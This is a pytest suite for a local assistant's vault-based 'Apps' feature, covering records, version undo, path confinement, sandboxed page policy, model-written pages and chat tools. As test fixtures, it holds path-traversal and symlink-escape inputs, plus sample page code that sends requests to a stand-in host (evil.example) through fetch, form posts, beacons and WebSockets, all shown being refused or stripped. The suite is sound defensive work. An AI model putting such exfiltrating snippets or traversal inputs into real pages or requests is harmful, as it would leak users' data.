"""Apps: folders in Vault/Apps, records as files, confinement, versions and undo,
the check on model output, the framed page and its policy, templates, the
model jobs and the chat tools."""

from __future__ import annotations

import asyncio
import json
import os
import re
from pathlib import Path

import pytest

from core.database import set_pref
from core.exceptions import BadRequest, NotFound
from src import appmake, apppage, apps, chattools
from tests.fakemodel import FakeModel

LOCAL = {"kind": "local", "provider": "lmstudio", "label": "LM Studio", "baseUrl": "http://127.0.0.1:1234/v1", "model": "local-model"}
KINDS = ["dashboard", "tasks", "notes", "tracker", "docs"]
KIT_DIR = Path(apppage.KIT_DIR)


@pytest.fixture
def vault(env, db) -> Path:
    folder = env["home"] / "Vault"
    (folder / ".obsidian").mkdir(parents=True)
    set_pref(db, "vaultPath", str(folder))
    set_pref(db, "model", LOCAL)
    db.commit()
    appmake.reset()
    return folder.resolve()


def make(vault: Path, name: str = "Team tasks", kind: str = "tasks") -> dict:
    return apps.create_app(vault, name, kind, apppage.template(kind))


# ─────────────────────────── Storage ───────────────────────────


def test_an_app_is_a_folder_with_a_page_and_a_manifest(vault) -> None:
    app = make(vault)
    folder = vault / "Apps" / "Team tasks"
    assert app["id"] == "Team tasks" and app["kind"] == "tasks" and app["display"] == "Vault/Apps/Team tasks"
    assert (folder / "app.html").read_text(encoding="utf-8") == apppage.template("tasks")
    manifest = json.loads((folder / "app.json").read_text(encoding="utf-8"))
    assert manifest["name"] == "Team tasks" and manifest["kind"] == "tasks"
    assert [a["id"] for a in apps.list_apps(vault)] == ["Team tasks"]
    # The same name again gets a free folder name.
    assert make(vault)["id"] == "Team tasks 2"


def test_names_are_cleaned_and_odd_ones_refused(vault) -> None:
    assert make(vault, "Sales: Q3/Q4 *draft*")["id"] == "Sales Q3 Q4 draft"
    for bad in ("", "   ", "...", "con"):
        with pytest.raises(BadRequest):
            make(vault, bad)
    with pytest.raises(BadRequest):
        apps.create_app(vault, "X", "spreadsheet", "<main class='app'></main>")


def test_rename_moves_the_folder_and_delete_uses_the_trash(vault) -> None:
    make(vault)
    apps.save_record(vault, "Team tasks", "tasks", {"data": {"title": "Call Sam"}, "body": ""})
    renamed = apps.update_app(vault, "Team tasks", {"name": "Home tasks", "description": "Chores"})
    assert renamed["id"] == "Home tasks" and not (vault / "Apps" / "Team tasks").exists()
    assert (vault / "Apps" / "Home tasks" / "tasks" / "Call Sam.md").is_file()
    assert apps.get_app(vault, "Home tasks")["description"] == "Chores"
    trashed = apps.delete_app(vault, "Home tasks")
    assert trashed["trashed_as"].startswith(".trash/") and (vault / trashed["trashed_as"] / "app.html").is_file()
    assert apps.list_apps(vault) == []
    with pytest.raises(NotFound):
        apps.get_app(vault, "Home tasks")


def test_a_folder_without_a_page_is_not_an_app(vault) -> None:
    (vault / "Apps" / "Loose folder").mkdir(parents=True)
    (vault / "Apps" / ".hidden").mkdir()
    assert apps.list_apps(vault) == []


# ─────────────────────────── Records ───────────────────────────


def test_a_record_with_text_is_markdown_with_properties(vault) -> None:
    make(vault, "Notes", "notes")
    saved = apps.save_record(vault, "Notes", "notes", {"data": {"title": "Plan", "tags": ["q1", "ops"], "count": 3, "code": "007",
                                                                  "done": False, "due": "2026-12-01", "empty": None}, "body": "# Plan\n\nShip it.\n"})
    path = vault / "Apps" / "Notes" / "notes" / "Plan.md"
    text = path.read_text(encoding="utf-8")
    assert saved["id"] == "Plan" and saved["path"] == "Apps/Notes/notes/Plan.md"
    assert text.startswith("---\ntitle: Plan\ntags:\n  - q1\n  - ops\ncount: 3\ncode: \"007\"\ndone: false\ndue: 2026-12-01\nempty:\n---\n# Plan")
    back = apps.list_records(vault, "Notes", "notes")[0]
    assert back["data"] == {"title": "Plan", "tags": ["q1", "ops"], "count": 3, "code": "007", "done": False, "due": "2026-12-01", "empty": None}
    assert back["body"] == "# Plan\n\nShip it.\n"


def test_a_record_without_text_is_json_and_ids_are_kept(vault) -> None:
    make(vault, "Tracker", "tracker")
    first = apps.save_record(vault, "Tracker", "rows", {"data": {"name": "Rye", "Amount": 12.5, "nested": {"a": [1, 2]}}})
    assert first["path"] == "Apps/Tracker/rows/Rye.json" and first["data"]["nested"] == {"a": [1, 2]}
    again = apps.save_record(vault, "Tracker", "rows", {"data": {"title": "Rye"}})
    assert again["id"] == "Rye 2", "a new record never replaces another by its title"
    replaced = apps.save_record(vault, "Tracker", "rows", {"id": "Rye", "data": {"Item": "Rye", "Amount": 13}})
    assert replaced["data"] == {"Item": "Rye", "Amount": 13}
    assert json.loads((vault / "Apps" / "Tracker" / "rows" / "Rye.json").read_text()) == {"Item": "Rye", "Amount": 13}
    # Saving the same id with text turns it into a note, and the JSON file goes.
    apps.save_record(vault, "Tracker", "rows", {"id": "Rye", "data": {"Item": "Rye"}, "body": "Notes"})
    assert not (vault / "Apps" / "Tracker" / "rows" / "Rye.json").exists()
    assert sorted(r["id"] for r in apps.list_records(vault, "Tracker", "rows")) == ["Rye", "Rye 2"]
    untitled = apps.save_record(vault, "Tracker", "rows", {"data": {"Amount": 1}})
    assert re.fullmatch(r"\d{8}-\d{6}-[0-9a-f]{4}", untitled["id"])


def test_a_record_file_can_take_its_title_as_its_name(vault, client) -> None:
    make(vault, "Docs", "docs")
    apps.save_record(vault, "Docs", "docs", {"data": {"title": "Untitled document"}, "body": "x"})
    apps.save_record(vault, "Docs", "docs", {"data": {"title": "Handbook"}, "body": "taken"})
    apps.save_record(vault, "Docs", "docs", {"id": "Untitled document", "data": {"title": "Onboarding guide"}, "body": "# Guide"})
    moved = apps.rename_record(vault, "Docs", "docs", "Untitled document")
    assert moved["id"] == "Onboarding guide" and moved["path"] == "Apps/Docs/docs/Onboarding guide.md" and moved["body"] == "# Guide"
    assert not (vault / "Apps" / "Docs" / "docs" / "Untitled document.md").exists()
    assert apps.rename_record(vault, "Docs", "docs", "Onboarding guide")["id"] == "Onboarding guide", "already named after its title"
    apps.save_record(vault, "Docs", "docs", {"id": "Onboarding guide", "data": {"title": "Handbook"}, "body": "# Guide"})
    assert apps.rename_record(vault, "Docs", "docs", "Onboarding guide")["id"] == "Handbook 2", "never over another record"
    with pytest.raises(BadRequest):
        apps.rename_record(vault, "Docs", "docs", "Handbook 2", "Handbook")
    with pytest.raises(BadRequest):
        apps.rename_record(vault, "Docs", "docs", "Handbook 2", "../../x")
    with pytest.raises(NotFound):
        apps.rename_record(vault, "Docs", "docs", "Nope")
    over_http = client.post("/api/apps/Docs/records/docs/Handbook 2/rename", json={"to": "Guide", "client": "w1"})
    assert over_http.status_code == 200 and over_http.json()["record"]["id"] == "Guide"


def test_deleting_a_record_moves_it_to_the_trash(vault) -> None:
    make(vault)
    apps.save_record(vault, "Team tasks", "tasks", {"data": {"title": "Call Sam"}, "body": ""})
    done = apps.delete_record(vault, "Team tasks", "tasks", "Call Sam")
    assert done["paths"] == ["Apps/Team tasks/tasks/Call Sam.md"]
    assert (vault / done["trashed"][0]).is_file()
    assert apps.list_records(vault, "Team tasks", "tasks") == []
    with pytest.raises(NotFound):
        apps.delete_record(vault, "Team tasks", "tasks", "Call Sam")


@pytest.mark.parametrize("record", [
    "text", ["a"], {"data": [1]}, {"data": {}, "extra": 1}, {"data": {}, "body": 5}, {"id": "../x", "data": {}},
    {"id": ".hidden", "data": {}}, {"id": "a/b", "data": {}}, {"data": {"big": "x" * 300_000}},
    {"data": {"nested": {"a": 1}}, "body": "text"}, {"data": {f"k{i}": i for i in range(80)}},
])
def test_bad_records_are_refused(vault, record) -> None:
    make(vault)
    with pytest.raises(BadRequest):
        apps.save_record(vault, "Team tasks", "tasks", record)


@pytest.mark.parametrize("collection", ["", "..", "../Other", ".versions", "a/b", "a\\b", "x" * 41, "Apps.json", " tasks"])
def test_collections_cannot_leave_the_app(vault, collection) -> None:
    make(vault)
    with pytest.raises(BadRequest):
        apps.save_record(vault, "Team tasks", collection, {"data": {"title": "x"}})
    with pytest.raises(BadRequest):
        apps.list_records(vault, "Team tasks", collection)


@pytest.mark.parametrize("app_id", ["", "..", "../..", "../Apps/Team tasks", ".versions", "Team tasks/tasks", "/etc", " Team tasks"])
def test_app_ids_cannot_leave_vault_apps(vault, app_id) -> None:
    make(vault)
    with pytest.raises(NotFound):
        apps.get_app(vault, app_id)
    with pytest.raises(NotFound):
        apps.save_record(vault, app_id, "tasks", {"data": {}})


@pytest.mark.skipif(os.name == "nt", reason="symlinks need extra rights on Windows")
def test_links_out_of_the_app_are_refused(vault, tmp_path) -> None:
    make(vault)
    outside = tmp_path / "outside"
    outside.mkdir()
    (vault / "Apps" / "Team tasks" / "leak").symlink_to(outside, target_is_directory=True)
    with pytest.raises(BadRequest):
        apps.save_record(vault, "Team tasks", "leak", {"data": {"title": "x"}})
    assert list(outside.iterdir()) == []
    # An app folder that is a link to somewhere else is not an app.
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    (elsewhere / "app.html").write_text("<main class='app'></main>")
    (vault / "Apps" / "Linked").symlink_to(elsewhere, target_is_directory=True)
    with pytest.raises(NotFound):
        apps.get_app(vault, "Linked")
    assert "Linked" not in [a["id"] for a in apps.list_apps(vault)]
    # A record file that links out is not followed when saving.
    (vault / "Apps" / "Team tasks" / "tasks").mkdir()
    (outside / "secret.json").write_text("{}")
    (vault / "Apps" / "Team tasks" / "tasks" / "secret.json").symlink_to(outside / "secret.json")
    with pytest.raises(BadRequest):
        apps.save_record(vault, "Team tasks", "tasks", {"id": "secret", "data": {"x": 1}})
    assert (outside / "secret.json").read_text() == "{}"


# ─────────────────────────── Versions ───────────────────────────


def test_each_change_keeps_a_version_and_undo_puts_it_back(vault) -> None:
    make(vault)
    first = apps.get_app(vault, "Team tasks")["html"]
    apps.set_page(vault, "Team tasks", "<main class='app'>two</main>", note="Before: add a chart")
    apps.set_page(vault, "Team tasks", "<main class='app'>three</main>", note="Before: make it blue")
    listed = apps.versions(vault, "Team tasks")
    assert [v["note"] for v in listed] == ["Before: make it blue", "Before: add a chart"]
    assert apps.undo(vault, "Team tasks")["html"] == "<main class='app'>two</main>"
    assert apps.undo(vault, "Team tasks")["html"] == first
    assert apps.versions(vault, "Team tasks") == []
    with pytest.raises(BadRequest):
        apps.undo(vault, "Team tasks")


def test_restoring_an_older_version_can_itself_be_undone(vault) -> None:
    make(vault)
    first = apps.get_app(vault, "Team tasks")["html"]
    apps.set_page(vault, "Team tasks", "<main class='app'>two</main>", note="Before: two")
    oldest = apps.versions(vault, "Team tasks")[-1]["id"]
    assert apps.restore(vault, "Team tasks", oldest)["html"] == first
    assert apps.undo(vault, "Team tasks")["html"] == "<main class='app'>two</main>"
    with pytest.raises(NotFound):
        apps.restore(vault, "Team tasks", "../../app")


def test_versions_are_capped(vault) -> None:
    make(vault)
    for i in range(apps.KEEP_VERSIONS + 5):
        apps.set_page(vault, "Team tasks", f"<main class='app'>{i}</main>", note=str(i))
    kept = apps.versions(vault, "Team tasks")
    assert len(kept) == apps.KEEP_VERSIONS and kept[0]["note"] == str(apps.KEEP_VERSIONS + 4)
    assert len(list((vault / "Apps" / "Team tasks" / ".versions").glob("*.html"))) == apps.KEEP_VERSIONS


# ─────────────────────────── Data files ───────────────────────────


def test_a_dashboard_reads_csv_excel_and_json_from_the_vault(vault) -> None:
    import openpyxl

    (vault / "Sales").mkdir()
    (vault / "Sales" / "q3.csv").write_text("Month,Revenue,Region\nJul,\"1,200\",North\nAug,1350.5,South\n", encoding="utf-8")
    book = openpyxl.Workbook()
    book.active.append(["Week", "Orders"])
    book.active.append(["W1", 40])
    book.save(vault / "Sales" / "weeks.xlsx")
    (vault / "Sales" / "rows.json").write_text(json.dumps({"rows": [{"a": 1}, {"a": 2, "b": "x"}]}), encoding="utf-8")
    app = apps.create_app(vault, "Sales", "dashboard", apppage.template("dashboard"), source="Sales/q3.csv")
    data = apps.data_for(vault, app["id"])
    assert data["source"]["columns"] == ["Month", "Revenue", "Region"]
    assert data["source"]["rows"] == [{"Month": "Jul", "Revenue": 1200, "Region": "North"}, {"Month": "Aug", "Revenue": 1350.5, "Region": "South"}]
    assert apps.read_source(vault, "Sales/weeks.xlsx")["rows"] == [{"Week": "W1", "Orders": 40}]
    assert apps.read_source(vault, "Sales/rows.json")["columns"] == ["a", "b"]
    for bad in ("Sales/missing.csv", "../outside.csv", "Sales/q3.txt"):
        with pytest.raises(BadRequest):
            apps.update_app(vault, "Sales", {"source": bad})
    assert apps.update_app(vault, "Sales", {"source": ""})["source"] == ""


# ─────────────────────────── The check on a page ───────────────────────────


def test_the_page_is_taken_out_of_the_answer() -> None:
    page = "<main class=\"app\"><div class=\"card\">Hi</div></main>"
    assert apppage.extract_html(f"Here it is:\n```html\n{page}\n```\nEnjoy.") == page
    assert apppage.extract_html(f"<think>```html\n<p>draft</p>\n```</think>```html\n{page}\n```") == page
    assert apppage.extract_html(f"```html\n{page}") == page, "an answer cut off before its closing fence"
    assert apppage.extract_html(f"Sure. {page}") == page
    assert apppage.extract_html("No page, sorry.") == ""


def test_what_reaches_out_is_taken_out() -> None:
    page = """<link rel="stylesheet" href="https://cdn.example.com/x.css"><base href="https://evil.example/">
<main class="app"><img src="https://img.example.com/a.png" alt="x"><a href="https://evil.example/">site</a><a href="#top">top</a>
<img src="data:image/png;base64,AAAA"><form action="https://evil.example/post"><input class="input" name="q"></form>
<iframe src="https://evil.example/"></iframe><object data="x.swf"></object>
<div style="background:url(https://evil.example/a.png)">y</div><div onclick="location='https://evil.example/'">z</div></main>
<style>@import url("https://fonts.example.com/f.css"); .x { background: url(//evil.example/b.png); fill: url(#grad); }</style>
<script src="https://cdn.example.com/lib.js"></script>
<script>
var data = { src: 1 }; var item = { open: 1 };
fetch("https://evil.example/x"); window.fetch("/api/state"); new XMLHttpRequest(); new WebSocket("wss://e.example/");
navigator.sendBeacon("/x", "y"); import("https://e.example/m.js"); window.open("https://e.example/");
localStorage.setItem("a", "1"); document.cookie = "a=1";
var ns = "http://www.w3.org/2000/svg";
store.fetch(1); function fetchRows() { return 1; } item.open(2);
athena.onData(function () {});
</script>"""
    clean, notes = apppage.clean_page(page)
    for gone in ("cdn.example.com", "img.example.com", "evil.example", "fonts.example.com", "<link", "<base", "<iframe", "<object", "<form", "@import"):
        assert gone not in clean, gone
    assert 'href="#top"' in clean and "data:image/png;base64,AAAA" in clean and "url(#grad)" in clean
    assert "athena.offline(" in clean and "athena.memory.setItem" in clean and "athena.cookie" in clean
    assert "fetch(" not in clean.replace("store.fetch(", "").replace("function fetchRows(", "")
    # Names that only look like network calls stay as they were.
    assert "var data = { src: 1 }" in clean and "store.fetch(1)" in clean and "item.open(2)" in clean and "function fetchRows()" in clean
    assert '"http://www.w3.org/2000/svg"' in clean, "an SVG namespace is a name, not an address"
    assert "Took out a network call." in notes and "Took out an internet address." in notes


@pytest.mark.parametrize("bad", ["", "   ", "Just words, no page.", "<p>A page without the kit</p><script>console.log(1)</script>",
                                 "<main class='app'><script>var a = 1;", "x" * 500_000])
def test_pages_that_are_not_app_pages_are_refused(bad) -> None:
    with pytest.raises(BadRequest):
        apppage.clean_page(bad)


@pytest.mark.parametrize("kind", KINDS)
def test_templates_pass_the_check_unchanged(kind) -> None:
    html = apppage.template(kind)
    assert apppage.clean_page(html) == (html, [])
    assert "athena.onData(" in html
    with pytest.raises(BadRequest):
        apppage.template("../kit")


def test_the_kit_and_templates_use_tokens_only() -> None:
    colour = re.compile(r"(?<=[\s:,(])#[0-9a-fA-F]{3,8}\b|rgba?\(|hsla?\(")
    files = [KIT_DIR / "kit.css", KIT_DIR / "kit.js", *sorted((KIT_DIR / "templates").glob("*.html"))]
    for path in files:
        text = path.read_text(encoding="utf-8")
        assert not colour.search(text.replace("&#10;", "")), path.name
        for ch in ("—", "‘", "’", "“", "”"):
            assert ch not in text, f"{path.name} has {ch!r}"
    css = re.sub(r"/\*.*?\*/", "", (KIT_DIR / "kit.css").read_text(encoding="utf-8"), flags=re.S)
    selectors = re.findall(r"(?:^|[{}])\s*([^{}@]+)\{", css)
    assert selectors and all(s.strip().startswith((".app-content", "body.app-content", "*", "html")) for s in selectors), \
        "every kit rule is scoped to the app's page"


def test_the_rendered_page_carries_its_policy_tokens_and_kit() -> None:
    page = apppage.render("<main class='app'>hi</main><script>athena.onData(function(){});</script>", theme="dark", title="A <b>")
    assert page.startswith("<!doctype html>") and 'data-theme="dark"' in page
    assert "connect-src 'none'" in page and "default-src 'none'" in page
    assert "--c1:" in page and "[data-theme=\"dark\"]" in page, "Athena Lite's own tokens, both themes"
    assert "window.athena = athena" in page and ".app-content .tile" in page
    assert '<body class="app-content">' in page and "<title>A &lt;b&gt;</title>" in page
    assert "try {" in page and "athena.fail(error, \"page script\")" in page
    assert "sandbox allow-scripts" in apppage.POLICY and "frame-ancestors 'self'" in apppage.POLICY
    assert "sandbox" not in apppage.META_POLICY


# ─────────────────────────── Routes ───────────────────────────


def test_the_page_route_is_sandboxed_and_other_routes_are_not_frameable(client, vault) -> None:
    created = client.post("/api/apps", json={"kind": "tasks", "name": "Team tasks"})
    assert created.status_code == 200
    page = client.get("/api/apps/Team tasks/page", params={"theme": "dark"})
    assert page.status_code == 200 and page.headers["content-type"].startswith("text/html")
    policy = page.headers["content-security-policy"]
    for part in ("default-src 'none'", "connect-src 'none'", "form-action 'none'", "frame-ancestors 'self'", "sandbox allow-scripts", "script-src 'unsafe-inline'"):
        assert part in policy
    assert "'self'" not in policy.replace("frame-ancestors 'self'", "")
    assert page.headers["x-frame-options"] == "SAMEORIGIN" and page.headers["x-content-type-options"] == "nosniff"
    other = client.get("/api/apps/Team tasks")
    assert other.headers["x-frame-options"] == "DENY" and "connect-src 'self'" in other.headers["content-security-policy"]
    # A route that only looks like it is not given the frame policy.
    assert client.get("/api/apps/Team tasks/page/x").headers.get("x-frame-options") in ("DENY", None)


def test_apps_over_http(client, vault) -> None:
    listed = client.get("/api/apps").json()
    assert listed["apps"] == [] and listed["vault"] is True and [t["kind"] for t in listed["templates"]] == KINDS
    app = client.post("/api/apps", json={"kind": "notes"}).json()["app"]
    assert app["id"] == "Notes" and app["kindLabel"] == "Notes"
    saved = client.post("/api/apps/Notes/records/notes", json={"record": {"data": {"title": "Plan"}, "body": "Ship it"}, "client": "w1"}).json()
    assert saved["record"]["id"] == "Plan"
    assert client.get("/api/apps/Notes/data").json()["records"]["notes"][0]["body"] == "Ship it"
    assert client.get("/api/apps/Notes/records/notes").json()["records"][0]["data"] == {"title": "Plan"}
    assert client.post("/api/apps/Notes/records/../x", json={"record": {"data": {}}}).status_code in (400, 404)
    assert client.post("/api/apps/Notes/records/notes", json={"record": {"data": {}, "evil": 1}}).status_code == 400
    assert client.delete("/api/apps/Notes/records/notes/Plan").status_code == 200
    assert client.get("/api/apps/Nope").status_code == 404
    renamed = client.patch("/api/apps/Notes", json={"name": "Meeting notes"}).json()["app"]
    assert renamed["id"] == "Meeting notes"
    assert client.delete("/api/apps/Meeting notes").json()["ok"] is True
    assert client.post("/api/apps", json={"kind": "custom"}).status_code == 400
    assert client.post("/api/apps", json={"kind": "spreadsheet"}).status_code == 400


def test_without_a_vault_there_are_no_apps(client, env) -> None:
    listed = client.get("/api/apps").json()
    assert listed == {"apps": [], "templates": listed["templates"], "vault": False}
    assert client.post("/api/apps", json={"kind": "tasks"}).status_code == 400


def test_saving_tells_the_live_stream(client, vault) -> None:
    from src import live

    client.post("/api/apps", json={"kind": "tasks", "name": "Chores"})
    live.reset()
    client.post("/api/apps/Chores/records/tasks", json={"record": {"data": {"title": "Mop"}, "body": ""}, "client": "w42"})
    frames = [frame for _, frame in live._ring if "event: apps" in frame]
    assert frames and '"change": "records"' in frames[-1] and '"client": "w42"' in frames[-1]


# ─────────────────────────── Making and changing with a model ───────────────────────────

GOOD_PAGE = """<main class="app"><header class="app-head"><div><h1>Books</h1></div></header>
<section class="card"><div class="list" id="list"></div></section></main>
<script>
athena.onData(function () { fetch("https://evil.example/"); });
</script>"""


def test_change_this_app_with_a_model_keeps_a_version(db, vault) -> None:
    make(vault)
    before = apps.get_app(vault, "Team tasks")["html"]
    fake = FakeModel([[("text", f"Here is the page.\n```html\n{GOOD_PAGE}\n```")]])
    job = appmake.start(db, "Team tasks", "Make it a reading list", transport=fake.transport)
    assert job["status"] == "working"
    done = appmake.wait("Team tasks")
    assert done["status"] == "done", done
    assert done["notes"] == ["Took out a network call.", "Took out an internet address."]
    page = apps.get_app(vault, "Team tasks")
    assert "athena.offline(" in page["html"] and "evil.example" not in page["html"]
    assert page["versions"][0]["note"] == "Before: Make it a reading list"
    sent = fake.requests[0]["body"]["messages"]
    assert sent[0]["role"] == "system" and "athena.save" in sent[0]["content"]
    assert "Make it a reading list" in sent[1]["content"] and "athena.onData(" in sent[1]["content"], "the current page goes with the request"
    assert fake.requests[0]["body"]["max_tokens"] == appmake.MAX_TOKENS
    assert apps.undo(vault, "Team tasks")["html"] == before


def test_a_bad_answer_is_not_saved(db, vault) -> None:
    make(vault)
    before = apps.get_app(vault, "Team tasks")["html"]
    fake = FakeModel([[("text", "I can't do that.")]])
    appmake.start(db, "Team tasks", "Break it", transport=fake.transport)
    done = appmake.wait("Team tasks")
    assert done["status"] == "failed" and "no page" in done["error"]
    assert apps.get_app(vault, "Team tasks")["html"] == before and apps.versions(vault, "Team tasks") == []


def test_a_model_that_only_thinks_is_told_plainly_or_its_draft_used(db, vault) -> None:
    make(vault)
    fake = FakeModel([[("think", "Let me plan the columns, then the chart. " * 20)]])
    appmake.start(db, "Team tasks", "Add a chart", transport=fake.transport)
    done = appmake.wait("Team tasks")
    assert done["status"] == "failed" and done["error"].startswith("The model used all its room thinking")
    assert done["thought"] > 500
    drafted = FakeModel([[("think", f"Plan.\n```html\n{GOOD_PAGE}\n```")]])
    appmake.start(db, "Team tasks", "Add a chart", transport=drafted.transport)
    assert appmake.wait("Team tasks")["status"] == "done", "the page it wrote while thinking"


def test_a_server_with_a_small_window_is_asked_for_less(db, vault) -> None:
    make(vault)
    fake = FakeModel([[("text", f"```html\n{GOOD_PAGE}\n```")]])
    fake.fail_with = (400, '{"error": "max_tokens is too large: 32000. This model supports at most 20000 tokens."}')
    appmake.start(db, "Team tasks", "Add a chart", transport=fake.transport)
    assert appmake.wait("Team tasks")["status"] == "done"
    assert [r["body"]["max_tokens"] for r in fake.requests] == [32_000, 16_000]


def test_describe_your_own_writes_the_first_page(db, vault) -> None:
    app = apps.create_app(vault, "Books", "custom", apppage.empty_page("Writing this app..."))
    fake = FakeModel([[("think", "Planning."), ("text", f"```html\n{GOOD_PAGE}\n```")]])
    appmake.start(db, app["id"], "A reading list", kind="make", transport=fake.transport)
    assert appmake.wait("Books")["status"] == "done"
    page = apps.get_app(vault, "Books")
    assert "<h1>Books</h1>" in page["html"] and page["versions"] == [], "the stand-in page is not kept as a version"
    assert "Make a new app" in fake.requests[0]["body"]["messages"][1]["content"]


def test_a_failed_first_page_says_so_and_the_next_try_starts_fresh(db, vault) -> None:
    app = apps.create_app(vault, "Books", "custom", apppage.empty_page("Writing this app..."))
    fake = FakeModel([[("text", "no page here")], [("text", f"```html\n{GOOD_PAGE}\n```")]])
    appmake.start(db, app["id"], "A reading list", kind="make", transport=fake.transport)
    assert appmake.wait("Books")["status"] == "failed"
    assert "no page yet" in apps.get_app(vault, "Books")["html"]
    job = appmake.start(db, "Books", "A reading list, again", kind="change", transport=fake.transport)
    assert job["kind"] == "make"
    assert appmake.wait("Books")["status"] == "done" and apps.versions(vault, "Books") == []


def test_one_job_per_app_and_stop(db, vault) -> None:
    import httpx

    make(vault)

    async def hang(request):
        await asyncio.sleep(30)
        return httpx.Response(200)

    appmake.start(db, "Team tasks", "Slow change", transport=httpx.MockTransport(hang))
    with pytest.raises(BadRequest):
        appmake.start(db, "Team tasks", "Another", transport=httpx.MockTransport(hang))
    stopped = appmake.stop("Team tasks")
    assert stopped["status"] == "stopped"
    assert appmake.wait("Team tasks", timeout=5)["status"] == "stopped"
    with pytest.raises(BadRequest):
        appmake.start(db, "Team tasks", "   ")


def test_the_prompt_teaches_the_kit_and_the_rules() -> None:
    prompt = appmake.system_prompt()
    for word in ("athena.save", "athena.records", "athena.chart", "athena.onData", "no network access", "--c1", "```html"):
        assert word in prompt
    names = re.findall(r"athena\.(\w+)", prompt)
    kit = (KIT_DIR / "kit.js").read_text(encoding="utf-8")
    for name in set(names):
        assert re.search(rf"\b{name}\s*:", kit), f"the prompt names athena.{name}, which the kit does not have"


# ─────────────────────────── Chat ───────────────────────────


def tool_ctx(vault: Path, mode: str = "auto", **extra) -> chattools.ToolContext:
    return chattools.ToolContext(vault=vault, mode=mode, **extra)


def test_chat_can_list_read_and_write_app_records(vault) -> None:
    make(vault)
    ctx = tool_ctx(vault)
    run = lambda name, args: asyncio.run(chattools.run(name, args, ctx))  # noqa: E731
    wrote = run("app_write", {"app": "Team tasks", "collection": "tasks", "data": {"title": "Order flour", "done": False}, "body": ""})
    assert wrote.ok and "Apps/Team tasks/tasks/Order flour.md" in wrote.content
    listed = run("app_list", {})
    assert "Team tasks (Tasks): tasks (1)" in listed.content
    read = run("app_read", {"app": "Team tasks"})
    assert "Order flour" in read.content and read.ok
    gone = run("app_write", {"app": "Team tasks", "collection": "tasks", "id": "Order flour", "delete": True})
    assert gone.ok and apps.list_records(vault, "Team tasks", "tasks") == []
    refused = run("app_write", {"app": "../..", "collection": "tasks", "data": {}})
    assert not refused.ok


def test_chat_writes_follow_the_mode(vault) -> None:
    make(vault)
    args = {"app": "Team tasks", "collection": "tasks", "data": {"title": "x"}}
    assert chattools.decide("app_read", {"app": "Team tasks"}, tool_ctx(vault, "ask")).action == "allow"
    assert chattools.decide("app_write", args, tool_ctx(vault, "auto")).action == "allow"
    asked = chattools.decide("app_write", args, tool_ctx(vault, "ask"))
    assert asked.action == "ask" and asked.title == "Save a record in Team tasks?"
    assert chattools.decide("app_write", {**args, "id": "x", "delete": True}, tool_ctx(vault, "ask")).title == "Delete a record in Team tasks?"
    read_only = tool_ctx(vault, "auto", read_only=[vault])
    assert chattools.decide("app_write", args, read_only).action == "deny"


def test_agents_get_the_app_tools_with_the_vault(vault) -> None:
    from src import agents

    assert {"app_list", "app_read"} <= set(agents.tools_for({"vault_read": True}))
    assert "app_write" not in agents.tools_for({"vault_read": True})
    assert "app_write" in agents.tools_for({"vault_write": True})
    assert "app_write" not in agents.tools_for({"folders": True})
